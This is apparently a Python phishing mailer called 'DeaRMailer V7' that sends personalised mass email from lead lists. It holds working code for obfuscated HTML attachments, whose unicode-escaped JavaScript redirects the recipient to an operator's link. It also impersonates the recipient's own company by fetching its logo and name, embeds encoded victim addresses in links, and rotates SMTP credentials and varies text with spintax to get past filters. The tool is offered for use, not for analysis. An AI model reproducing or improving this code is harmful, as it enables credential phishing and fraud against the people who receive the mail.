#!/usr/bin/env python3
"""
DeaRMailer V7 — Upgraded reference mailer
- Full {{Linx}} placeholder engine + spintax
- Pluggable transport: SMTP / Direct‑to‑MX / HTTP API (SendGrid, Graph, SES)
- Modern ThreadPoolExecutor, logging, and cleaner error handling
- Optional QR data‑URI generation, logo CID auto‑embed, and legacy DemonHtml
"""

import os
import sys
import re
import random
import base64
import string
import time
import json
import uuid
import socket
import ssl
import logging
import urllib.request
import urllib.parse
import urllib.error
import codecs
import smtplib
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import List, Dict, Optional, Tuple
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email.mime.image import MIMEImage
from email.header import Header
from email.utils import formataddr
from base64 import encodebytes

import configparser
import dns.resolver

try:
    import requests
except Exception:
    requests = None

try:
    import qrcode
    from PIL import Image as PILImage

    HAS_QR = True
except Exception:
    HAS_QR = False

# ----------------------------------------------------------------------
# Logging
# ----------------------------------------------------------------------
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)-8s | %(message)s",
    datefmt="%H:%M:%S",
)
logger = logging.getLogger("linxmailer")

# ----------------------------------------------------------------------
# Attachment / Obfuscation Helpers (Legacy GOLD technique preserved)
# ----------------------------------------------------------------------
class AttachmentBuilder:
    """Replicates the original auto_code / DemonHtml obfuscation."""

    @staticmethod
    def auto_code(link: str) -> str:
        tt = (
            '<script language = "javascript" > document.write(unescape(\'<meta '
            'http-equiv="refresh" content="1;url=' + link + '">\')); </script>'
        )
        te = "".join(["\\u%04x" % (ord(c)) for c in tt])
        nt = '<script type="text/javascript">document.write(unescape(\'' + te + '\'))</script>'
        return nt

    @staticmethod
    def auto_code_html(text: str) -> str:
        ts = "".join(["\\u%04x" % (ord(c)) for c in text])
        tt = (
            '<script language = "javascript" > document.write(unescape(\''
            + ts + '\')); </script>'
        )
        te = "".join(["\\u%04x" % (ord(c)) for c in tt])
        nt = '<script type="text/javascript">document.write(unescape(\'' + te + '\'))</script>'
        return nt

    @staticmethod
    def demon_html(filepath: str) -> str:
        with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        obfuscated = AttachmentBuilder.auto_code_html(content)
        with open(filepath, "w", encoding="utf-8") as f:
            f.write(obfuscated)
        return filepath


# ----------------------------------------------------------------------
# Template Engine
# ----------------------------------------------------------------------
class TemplateEngine:
    _FIRST_NAMES = [
        "Sarah", "James", "Emily", "Michael", "Jessica", "David", "Ashley",
        "John", "Amanda", "Robert", "Jennifer", "William", "Elizabeth", "Daniel",
        "Stephanie", "Joseph", "Nicole", "Christopher", "Heather", "Brian",
    ]
    _LAST_NAMES = [
        "Mitchell", "Walker", "Smith", "Johnson", "Williams", "Brown", "Jones",
        "Garcia", "Miller", "Davis", "Rodriguez", "Martinez", "Hernandez",
        "Lopez", "Gonzalez", "Wilson", "Anderson", "Thomas", "Taylor", "Moore",
    ]

    def __init__(self, config: Dict[str, Dict[str, str]], leads_file: Optional[str] = None):
        # Flatten config for easy key lookup
        self.cfg_flat: Dict[str, str] = {}
        self.cfg_full = config
        for section, values in config.items():
            for k, v in values.items():
                self.cfg_flat[k.lower()] = v
                self.cfg_flat[f"{section.lower()}.{k.lower()}"] = v

        self.static_date = datetime.now()
        self._session_rand40 = self._rand_alnum(40)
        self._session_rand20 = self._rand_alnum(20)

        self._lead_domains: List[str] = []
        self._lead_bare: List[str] = []
        if leads_file and os.path.isfile(leads_file):
            with open(leads_file, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    e = line.strip().lower()
                    if "@" in e:
                        dom = e.split("@")[1]
                        self._lead_domains.append(dom)
                        bare = dom.split(".")[0]
                        self._lead_bare.append(bare)
            self._lead_domains = list(set(self._lead_domains))
            self._lead_bare = list(set(self._lead_bare))

    @staticmethod
    def _rand_alnum(length: int) -> str:
        return "".join(random.choices(string.ascii_letters + string.digits, k=length))

    @staticmethod
    def _rand_digits(length: int) -> str:
        return "".join(random.choices(string.digits, k=length))

    # ------------------------------------------------------------------
    # Spintax: {a|b|c}
    # ------------------------------------------------------------------
    def spintax(self, text: str) -> str:
        pattern = re.compile(r"\{([^{}]*\|[^{}]*)\}")
        while True:
            new_text, count = pattern.subn(lambda m: random.choice(m.group(1).split("|")), text)
            if count == 0:
                break
            text = new_text
        return text

    # ------------------------------------------------------------------
    # New {{Linx}} placeholders
    # ------------------------------------------------------------------
    def _resolve_new(self, text: str, email: str, recipient_name: str = "") -> str:
        user, domain = email.split("@", 1)
        domain_name = domain.split(".")[0]
        tld = ".".join(domain.split(".")[1:]) if "." in domain else ""
        now = datetime.now()

        def _logo_url() -> str:
            return f"https://logo.clearbit.com/{domain}"

        def _mx_record() -> str:
            try:
                ans = dns.resolver.resolve(domain, "MX")
                return str(ans[0].exchange).rstrip(".")
            except Exception:
                return ""

        def _qrcode_datauri() -> str:
            link = self.cfg_flat.get("qrcode_link", "")
            if not link or not HAS_QR:
                return ""
            try:
                img = qrcode.make(link)
                from io import BytesIO
                buf = BytesIO()
                img.save(buf, format="PNG")
                b64 = base64.b64encode(buf.getvalue()).decode()
                return f"data:image/png;base64,{b64}"
            except Exception:
                return ""

        def _mask_email() -> str:
            local = user
            dname = domain.rsplit(".", 1)[0] if "." in domain else domain
            ext = domain.rsplit(".", 1)[-1] if "." in domain else ""
            mlocal = (local[:3] + "**") if len(local) >= 3 else (local + "**")
            mdname = ("***" + dname[-2:]) if len(dname) >= 2 else "***"
            return f"{mlocal}@{mdname}.{ext}"

        def _rand_full_name() -> str:
            return f"{random.choice(self._FIRST_NAMES)} {random.choice(self._LAST_NAMES)}"

        def _company_from_domain() -> str:
            try:
                url = f"https://autocomplete.clearbit.com/v1/companies/suggest?query={domain}"
                with urllib.request.urlopen(url, timeout=5) as resp:
                    data = json.loads(resp.read())
                    return data[0].get("name", domain_name.capitalize())
            except Exception:
                return domain_name.capitalize()

        # Core mapping table
        mapping = {
            # --- Date / Time ---
            "LINXHOUR12": now.strftime("%I"),
            "LINXMINUTE": now.strftime("%M"),
            "LINXSECOND": now.strftime("%S"),
            "LINXDAY": now.strftime("%d"),
            "LINXMONTH": now.strftime("%m"),
            "LINXYEAR": now.strftime("%Y"),
            "LINXFULLDATE": now.strftime("%B %d, %Y %I:%M:%S"),
            "LINX2FULLDATE": now.strftime("%d/%m/%Y %H:%M:%S"),
            "LINXDATEONLY1": now.strftime("%b %d, %Y"),
            "LINXDATEONLY2": now.strftime("%d-%m-%Y"),
            "date": self.static_date.strftime("%d %B, %Y"),
            # --- Email / Identity ---
            "LINXEMAIL": email,
            "LINXB64EMAIL": base64.urlsafe_b64encode(email.encode()).decode().rstrip("="),
            "LINXMASKEMAIL": _mask_email(),
            "USER": user,
            "DOMAIN": domain,
            "UCNAME": domain_name.upper(),
            "CNAME": domain_name.capitalize(),
            "SCNAME": domain_name.lower(),
            "CSNAME": domain_name.lower(),
            "recipientName": recipient_name,
            "DOMC": _company_from_domain(),
            # --- Config / Company ---
            "companyName": self.cfg_flat.get("companyname", ""),
            "senderName": self.cfg_flat.get("sendername", ""),
            "fromName": self.cfg_flat.get("fromname", ""),
            "fromEmail": self.cfg_flat.get("fromemail", ""),
            "replyToName": self.cfg_flat.get("replytoname", ""),
            "replyToAddress": self.cfg_flat.get("replytoaddress", ""),
            "reference_number": self.cfg_flat.get("reference_number", ""),
            "priority": self.cfg_flat.get("priority", "medium"),
            # --- Random session ---
            "LINXRANDSTRING": self._session_rand40,
            "LINX2RANDSTRING": self._session_rand20,
            # --- Random names ---
            "RFNAME": random.choice(self._FIRST_NAMES),
            "RLNAME": random.choice(self._LAST_NAMES),
            "RFULLNAME": _rand_full_name(),
            # --- Domain pools from lead list ---
            "COMNAME": random.choice(self._lead_bare) if self._lead_bare else domain_name,
            "RANDCOM": random.choice(self._lead_domains) if self._lead_domains else domain,
            # --- Assets ---
            "logoUrl": _logo_url(),
            "logoCid": f"logo_{domain}.png",
            "qrcodeUrl": self.cfg_flat.get("qrcode_link", ""),
            "qrcodelink": self.cfg_flat.get("qrcode_link", ""),
            "qrcodeDataUri": _qrcode_datauri(),
            # --- MX ---
            "LINXMXRECORD": _mx_record(),
        }

        def repl(m: re.Match) -> str:
            key = m.group(1).strip()
            # Parameterised randoms: RSTRING12, RNUM6 etc.
            rm = re.match(r"^(RSTRING|RNUM)(\d{1,4})$", key)
            if rm:
                kind, num = rm.groups()
                num = int(num)
                if kind == "RSTRING":
                    return self._rand_alnum(min(num, 1000))
                else:
                    return self._rand_digits(min(num, 1000))
            return mapping.get(key, m.group(0))

        return re.sub(r"\{\{([A-Za-z0-9_]+)\}\}", repl, text)

    # ------------------------------------------------------------------
    # Legacy single-brace placeholders (backward compat)
    # ------------------------------------------------------------------
    def _resolve_legacy(self, text: str, email: str) -> str:
        user, domain = email.split("@", 1)
        domain_name = domain.split(".")[0]
        mename = user.capitalize()
        mename3 = mename[:3].upper() if len(mename) >= 3 else mename.upper()

        text = text.replace("{email}", email)
        text = text.replace("{year}", time.strftime("%Y"))
        text = text.replace("[year]", time.strftime("%Y"))
        text = text.replace("{equal}", "=")
        text = text.replace("{random}", self._rand_alnum(15))
        text = text.replace("[random]", self._rand_alnum(10))
        text = text.replace("{number}", self._rand_digits(15))
        text = text.replace("[number]", self._rand_digits(10))
        text = text.replace("{mename}", mename)
        text = text.replace("{mename3}", mename3)
        text = text.replace("{frmsite}", domain_name)
        text = text.replace("[frmsite]", domain_name)
        text = text.replace("{domain}", domain)
        text = text.replace("{comapnyname}", domain_name.capitalize())
        text = text.replace("{companyname}", domain_name.capitalize())
        text = text.replace(
            "{base64email}",
            base64.urlsafe_b64encode(email.encode()).decode().rstrip("="),
        )
        text = text.replace(
            "[base64email]",
            base64.urlsafe_b64encode(email.encode()).decode().rstrip("="),
        )
        text = text.replace("{hexemail}", email.encode("utf-8").hex())
        text = text.replace("{time}", time.strftime("%H:%M:%S %p"))
        text = text.replace("[sec]", time.strftime("%S"))
        text = text.replace("{sec}", time.strftime("%S"))
        text = text.replace("{secs}", self._rand_alnum(8))
        text = text.replace("{date}", time.strftime("%d %B, %Y"))
        text = text.replace("{dayoftheweek}", time.strftime("%A"))
        text = text.replace("{monthoftheyear}", time.strftime("%B"))
        text = text.replace(
            "[Time_own_format]",
            time.strftime("%d %B, %Y") + time.strftime("%H:%M:%S %p"),
        )

        # {number123}
        text = re.sub(
            r"\{number(\d+)\}", lambda m: self._rand_digits(int(m.group(1))), text
        )
        # {random123}
        text = re.sub(
            r"\{random(\d+)\}", lambda m: self._rand_alnum(int(m.group(1))), text
        )
        # {date+3} / {date-1}
        def _drepl(m):
            return (datetime.now() + timedelta(days=int(m.group(1)))).strftime("%d %B, %Y")
        text = re.sub(r"\{date([+-]?\d+)\}", _drepl, text)
        # urlencode(foo)
        text = re.sub(
            r"urlencode\((.*?)\)",
            lambda m: urllib.parse.quote_plus(m.group(1).encode("utf-8")),
            text,
            flags=re.DOTALL,
        )
        # base64{foo}
        text = re.sub(
            r"base64\{(.*?)\}",
            lambda m: base64.urlsafe_b64encode(m.group(1).encode()).decode().rstrip("="),
            text,
            flags=re.DOTALL,
        )
        # linkbind{url,tag}
        def _linkbind(m):
            parts = m.group(1).split(",")
            if len(parts) == 2:
                url_target, link_tag = parts[0].strip(), parts[1].strip()
                try:
                    payload = urllib.parse.urlencode({"dm_store_url": link_tag}).encode()
                    req = urllib.request.Request(
                        url_target,
                        data=payload,
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                    )
                    with urllib.request.urlopen(req, timeout=10) as resp:
                        poison = resp.read().decode()
                except Exception:
                    poison = "err"
                date = datetime.now().strftime("%Y%m%d%H%M%S")
                return (
                    f"{url_target}?service=mediafile&UID={self._rand_alnum(10)}"
                    f"&iTeamID={poison}&media_file_id={self._rand_alnum(21)}&date={date}"
                )
            return m.group(0)
        text = re.sub(r"linkbind\{(.*?)\}", _linkbind, text, flags=re.DOTALL)
        return text

    def process(self, text: str, email: str, recipient_name: str = "") -> str:
        text = self.spintax(text)
        text = self._resolve_new(text, email, recipient_name)
        text = self._resolve_legacy(text, email)
        return text


# ----------------------------------------------------------------------
# Transport Abstraction
# ----------------------------------------------------------------------
class SMTPTransport:
    def __init__(
        self,
        host: str,
        port: int,
        use_ssl: bool,
        use_auth: bool,
        user: str,
        pwd: str,
        timeout: int = 120,
    ):
        self.host = host
        self.port = port
        self.use_ssl = use_ssl
        self.use_auth = use_auth
        self.user = user
        self.pwd = pwd
        self.timeout = timeout

    def send(self, sender: str, recipients: List[str], msg_raw: str) -> bool:
        socket.setdefaulttimeout(self.timeout)
        try:
            if self.port == 465 and self.use_ssl:
                context = ssl.create_default_context()
                with smtplib.SMTP_SSL(self.host, self.port, context=context) as server:
                    server.ehlo()
                    if self.use_auth:
                        server.login(self.user, self.pwd)
                    server.sendmail(sender, recipients, msg_raw)
                return True
            else:
                with smtplib.SMTP(self.host, self.port) as server:
                    server.ehlo()
                    if self.use_ssl:
                        context = ssl.create_default_context()
                        server.starttls(context=context)
                        server.ehlo()
                    if self.use_auth:
                        server.login(self.user, self.pwd)
                    server.sendmail(sender, recipients, msg_raw)
                return True
        except Exception as e:
            logger.error(f"SMTP error [{self.host}:{self.port}] -> {e}")
            return False


class MXTransport(SMTPTransport):
    def __init__(
        self,
        domain: str,
        port: int = 25,
        use_ssl: bool = False,
        use_auth: bool = False,
        user: str = "",
        pwd: str = "",
    ):
        mx_hosts = self._resolve_mx(domain)
        if not mx_hosts:
            raise ValueError(f"No MX found for {domain}")
        super().__init__(mx_hosts[0], port, use_ssl, use_auth, user, pwd)
        self.mx_hosts = mx_hosts

    @staticmethod
    def _resolve_mx(domain: str) -> List[str]:
        try:
            ans = dns.resolver.resolve(domain, "MX")
            return [str(r.exchange).rstrip(".") for r in sorted(ans, key=lambda r: r.preference)]
        except Exception:
            return []

    def send(self, sender: str, recipients: List[str], msg_raw: str) -> bool:
        for host in self.mx_hosts:
            self.host = host
            logger.info(f"Trying MX {host} ...")
            if super().send(sender, recipients, msg_raw):
                return True
        return False


class APITransport:
    """Base for HTTP‑based (non‑SMTP) delivery."""

    def send(
        self,
        sender: str,
        recipients: List[str],
        subject: str,
        body_html: str,
        body_text: str = "",
    ) -> bool:
        raise NotImplementedError


class SendGridTransport(APITransport):
    def __init__(self, api_key: str):
        self.api_key = api_key
        if requests is None:
            raise RuntimeError("requests library required for API transport")

    def send(
        self,
        sender: str,
        recipients: List[str],
        subject: str,
        body_html: str,
        body_text: str = "",
    ) -> bool:
        url = "https://api.sendgrid.com/v3/mail/send"
        data = {
            "personalizations": [{"to": [{"email": r} for r in recipients]}],
            "from": {"email": sender},
            "subject": subject,
            "content": [
                {"type": "text/plain", "value": body_text or " "},
                {"type": "text/html", "value": body_html},
            ],
        }
        headers = {
            "Authorization": f"Bearer {self.api_key}",
            "Content-Type": "application/json",
        }
        try:
            r = requests.post(url, json=data, headers=headers, timeout=30)
            if r.status_code in (200, 202):
                return True
            logger.error(f"SendGrid HTTP {r.status_code}: {r.text[:200]}")
            return False
        except Exception as e:
            logger.error(f"SendGrid error: {e}")
            return False


class GraphAPITransport(APITransport):
    """Microsoft Graph /me/sendMail — zero SMTP on the wire from you."""

    def __init__(self, access_token: str, user_id: str = "me"):
        self.token = access_token
        self.user_id = user_id
        if requests is None:
            raise RuntimeError("requests library required")

    def send(
        self,
        sender: str,
        recipients: List[str],
        subject: str,
        body_html: str,
        body_text: str = "",
    ) -> bool:
        url = f"https://graph.microsoft.com/v1.0/users/{self.user_id}/sendMail"
        payload = {
            "message": {
                "subject": subject,
                "body": {"contentType": "HTML", "content": body_html},
                "toRecipients": [{"emailAddress": {"address": r}} for r in recipients],
            },
            "saveToSentItems": "false",
        }
        headers = {
            "Authorization": f"Bearer {self.token}",
            "Content-Type": "application/json",
        }
        try:
            r = requests.post(url, json=payload, headers=headers, timeout=30)
            if r.status_code == 202:
                return True
            logger.error(f"Graph API HTTP {r.status_code}: {r.text[:200]}")
            return False
        except Exception as e:
            logger.error(f"Graph API error: {e}")
            return False


# ----------------------------------------------------------------------
# Mailer Orchestrator
# ----------------------------------------------------------------------
class LinxMailer:
    def __init__(self, cfg: configparser.ConfigParser):
        self.cfg = cfg
        self.engine = TemplateEngine(
            config={s: dict(cfg.items(s)) for s in cfg.sections()},
            leads_file=cfg.get("OPTION", "leads", fallback="leads.txt"),
        )
        self.success_file = "successful_mx.txt"
        self._init_success_file()

    def _init_success_file(self):
        if not os.path.isfile(self.success_file):
            open(self.success_file, "a", encoding="utf-8").close()

    def _build_msg(self, email: str, recipient_name: str = "") -> MIMEMultipart:
        cfg = self.cfg
        name = self.engine.process(cfg.get("SEND INFO", "name", fallback=""), email, recipient_name)
        subject = self.engine.process(cfg.get("SEND INFO", "subject", fallback=""), email, recipient_name)
        fromemail = self.engine.process(cfg.get("SEND INFO", "fromemail", fallback=""), email, recipient_name)
        link = self.engine.process(cfg.get("SEND INFO", "link", fallback=""), email, recipient_name)
        msgtype = cfg.get("OPTION", "mstype", fallback="html")

        body_file = "message.html"
        if not os.path.isfile(body_file):
            raise FileNotFoundError(f"Template {body_file} missing")
        with open(body_file, "r", encoding="utf-8", errors="ignore") as f:
            raw_body = f.read()

        nmsg = self.engine.process(raw_body, email, recipient_name)
        nmsg = nmsg.replace("{link}", link)

        msg = MIMEMultipart("related")
        msg["From"] = formataddr((str(Header(name, "utf-8")), fromemail))
        msg["To"] = email
        msg["Subject"] = Header(subject, "utf-8")
        priority_val = cfg.get("SMTP", "priority", fallback="").lower()
        msg["X-Priority"] = "1" if priority_val == "high" else "3"

        # HTML body
        msg.attach(MIMEText(nmsg, msgtype, "utf-8"))

        # Logo auto‑embed if referenced
        logo_cid = f"logo_{email.split('@')[1]}.png"
        if f"cid:{logo_cid}" in nmsg:
            try:
                logo_url = f"https://logo.clearbit.com/{email.split('@')[1]}"
                logo_data = urllib.request.urlopen(logo_url, timeout=10).read()
                img = MIMEImage(logo_data)
                img.add_header("Content-ID", f"<{logo_cid}>")
                img.add_header("Content-Disposition", "inline", filename=logo_cid)
                msg.attach(img)
            except Exception as e:
                logger.warning(f"Logo embed failed for {email}: {e}")

        # Document attachment (usedoc)
        usedoc = cfg.get("DOC OPTION", "usedoc", fallback="false").lower() in ("true", "1", "yes")
        if usedoc:
            doc_name_tmpl = cfg.get("DOC OPTION", "docname", fallback="attach.html")
            doc_name = self.engine.process(doc_name_tmpl, email, recipient_name)
            doc_path = os.path.join("ATT", doc_name)
            os.makedirs("ATT", exist_ok=True)
            base_attach = "attach.html"
            if os.path.isfile(base_attach):
                with open(base_attach, "r", encoding="utf-8") as f:
                    doc_content = f.read()
            else:
                doc_content = nmsg
            doc_content = self.engine.process(doc_content, email, recipient_name)
            with open(doc_path, "w", encoding="utf-8") as f:
                f.write(doc_content)
            if cfg.get("DOC OPTION", "hide_html_code", fallback="false").lower() in ("true", "1", "yes"):
                AttachmentBuilder.demon_html(doc_path)
            part = MIMEBase("application", "octet-stream")
            part.set_payload(encodebytes(open(doc_path, "rb").read()).decode())
            part.add_header("Content-Transfer-Encoding", "base64")
            part.add_header(
                "Content-Disposition",
                "attachment",
                filename=(Header(os.path.basename(doc_path), "utf-8").encode()),
            )
            msg.attach(part)

        # AutoKillLink attachment (autohtml)
        autokilllink = cfg.get("DOC OPTION", "autohtml", fallback="false").lower() in ("true", "1", "yes")
        if autokilllink:
            link_code = AttachmentBuilder.auto_code(link)
            lk_name_tmpl = cfg.get("DOC OPTION", "docname", fallback="link.html")
            lk_name = f"{self.engine.process(lk_name_tmpl, email, recipient_name)}.htm"
            lk_path = os.path.join("ATT", lk_name)
            os.makedirs("ATT", exist_ok=True)
            with open(lk_path, "w", encoding="utf-8") as f:
                f.write(link_code)
            if cfg.get("DOC OPTION", "hide_html_code", fallback="false").lower() in ("true", "1", "yes"):
                AttachmentBuilder.demon_html(lk_path)
            part = MIMEBase("application", "octet-stream")
            part.set_payload(encodebytes(open(lk_path, "rb").read()).decode())
            part.add_header("Content-Transfer-Encoding", "base64")
            part.add_header(
                "Content-Disposition",
                "attachment",
                filename=(Header(os.path.basename(lk_path), "utf-8").encode()),
            )
            msg.attach(part)

        return msg

    def send_one(self, email: str, transport, sender: str, recipient_name: str = "") -> bool:
        try:
            msg = self._build_msg(email, recipient_name)
            raw = msg.as_string()
            if isinstance(transport, APITransport):
                # API path: need subject/body separately
                subject = msg["Subject"]
                body_html = msg.get_payload(0).get_payload(decode=True).decode("utf-8", errors="ignore")
                ok = transport.send(sender, [email], subject, body_html)
            else:
                ok = transport.send(sender, [email], raw)
            if ok:
                logger.info(f"SUCCESS {email}")
                with open(self.success_file, "a", encoding="utf-8") as f:
                    f.write(f"{email}\n")
            else:
                logger.warning(f"FAIL {email}")
            return ok
        except Exception as e:
            logger.error(f"EXCEPT {email}: {e}")
            return False


# ----------------------------------------------------------------------
# Helpers
# ----------------------------------------------------------------------
def load_smtp_pool(path: str = "smtp.txt") -> List[Dict]:
    pool: List[Dict] = []
    if not os.path.isfile(path):
        return pool
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for idx, line in enumerate(f):
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split(";")
            if len(parts) < 8:
                continue
            pool.append(
                {
                    "id": f"smtp{idx}",
                    "host": parts[0].strip(),
                    "port": int(parts[1].strip()),
                    "user": parts[2].strip(),
                    "pass": parts[3].strip(),
                    "smtp_from": parts[4].strip(),
                    "secure": parts[5].strip().lower() in ("true", "1", "yes"),
                    "authy": parts[6].strip().lower() in ("true", "1", "yes"),
                    "msg_from": parts[7].strip(),
                    "max": int(parts[8].strip()) if len(parts) > 8 and parts[8].strip().isdigit() else 1000,
                    "count": 0,
                }
            )
    return pool


# ----------------------------------------------------------------------
# Main
# ----------------------------------------------------------------------
def main():
    if not os.path.isfile("setup.ini"):
        logger.error("setup.ini not found")
        sys.exit(1)

    cfg = configparser.ConfigParser()
    cfg.read("setup.ini", encoding="utf-8")

    leads_file = cfg.get("OPTION", "leads", fallback="leads.txt")
    if not os.path.isfile(leads_file):
        logger.error(f"Leads file not found: {leads_file}")
        sys.exit(1)

    mailer = LinxMailer(cfg)
    threads = int(cfg.get("OPTION", "thread", fallback="10"))
    use_api = cfg.get("API", "enabled", fallback="false").lower() in ("true", "1", "yes")

    # Prepare transport skeleton
    transport = None
    if use_api:
        provider = cfg.get("API", "provider", fallback="sendgrid").lower()
        if provider == "sendgrid":
            transport = SendGridTransport(cfg.get("API", "api_key"))
        elif provider == "graph":
            transport = GraphAPITransport(cfg.get("API", "access_token"), cfg.get("API", "user_id", fallback="me"))
        else:
            logger.error(f"Unknown API provider: {provider}")
            sys.exit(1)
    else:
        smtpserv = cfg.get("SMTP", "smtpserv", fallback="")
        port = int(cfg.get("SMTP", "port", fallback="587"))
        secure = cfg.get("SMTP", "secure", fallback="false").lower() in ("true", "1", "yes")
        authy = cfg.get("SMTP", "authy", fallback="false").lower() in ("true", "1", "yes")
        user = cfg.get("SMTP", "username", fallback="")
        pwd = cfg.get("SMTP", "password", fallback="")
        sender = cfg.get("SMTP", "fromemail", fallback="") or user

        loadsmtp = cfg.get("SMTP", "loadsmtp", fallback="false").lower() in ("true", "1", "yes")
        pool = load_smtp_pool("smtp.txt") if loadsmtp else []
        if loadsmtp:
            logger.info(f"SMTP pool loaded: {len(pool)} entries")

    # Read leads
    leads: List[Tuple[str, str]] = []
    with open(leads_file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if line and "@" in line:
                m = re.search(r"<([^>]+)>", line)
                if m:
                    leads.append((m.group(1), line.split("<")[0].strip()))
                else:
                    leads.append((line, ""))

    use_pause = cfg.get("OPTION", "UsePause", fallback="false").lower() in ("true", "1", "yes")
    pause_after = int(cfg.get("OPTION", "AfterSendEmail", fallback="100"))
    pause_secs = int(cfg.get("OPTION", "PauseForSecs", fallback="10"))
    delay = int(cfg.get("OPTION", "delay", fallback="0"))

    # Filter leads
    ignore = cfg.get("OPTION", "ignoreemail", fallback="false").lower() in ("true", "1", "yes")
    igtype = cfg.get("OPTION", "igtype", fallback="exclude")
    ignlist = cfg.get("OPTION", "ignlist", fallback="").lower().split()

    filtered: List[Tuple[str, str]] = []
    for email, rname in leads:
        eml = email.lower()
        if ignore:
            found = any(word in eml for word in ignlist if word)
            if igtype == "exclude" and found:
                continue
            if igtype == "include" and not found:
                continue
        filtered.append((email, rname))

    # ------------------------------------------------------------------
    # Worker
    # ------------------------------------------------------------------
    def worker(item: Tuple[str, str]) -> bool:
        email, rname = item
        if delay:
            time.sleep(delay)
        try:
            if use_api:
                ok = mailer.send_one(email, transport, sender, rname)
                return ok

            # SMTP branch
            if pool:
                available = [p for p in pool if p["count"] < p["max"]]
                if not available:
                    logger.error("All SMTPs exhausted")
                    return False
                p = random.choice(available)
                p["count"] += 1
                t = SMTPTransport(
                    p["host"], p["port"], p["secure"], p["authy"], p["user"], p["pass"]
                )
                sender_addr = p["msg_from"] or p["smtp_from"] or p["user"]
            else:
                host = smtpserv
                if "{mx}" in host:
                    try:
                        dom = email.split("@")[1]
                        mx = MXTransport._resolve_mx(dom)
                        host = mx[0] if mx else host.replace("{mx}", "")
                    except Exception:
                        host = host.replace("{mx}", "")
                t = SMTPTransport(host, port, secure, authy, user, pwd)
                sender_addr = sender or user

            ok = mailer.send_one(email, t, sender_addr, rname)
            return ok
        except Exception as e:
            logger.error(f"Worker error for {email}: {e}")
            return False

    logger.info(f"Dispatching {len(filtered)} leads with {threads} workers")
    success = fail = 0
    with ThreadPoolExecutor(max_workers=threads) as ex:
        futures = {ex.submit(worker, item): item[0] for item in filtered}
        for idx, fut in enumerate(futures):
            if use_pause and (idx + 1) % pause_after == 0:
                logger.info(f"Pausing {pause_secs}s after {pause_after} sends...")
                time.sleep(pause_secs)
            try:
                ok = fut.result()
                if ok:
                    success += 1
                else:
                    fail += 1
            except Exception as e:
                logger.error(f"Future error: {e}")
                fail += 1

    logger.info(f"Done. Success={success} Fail={fail}")


if __name__ == "__main__":
    main()
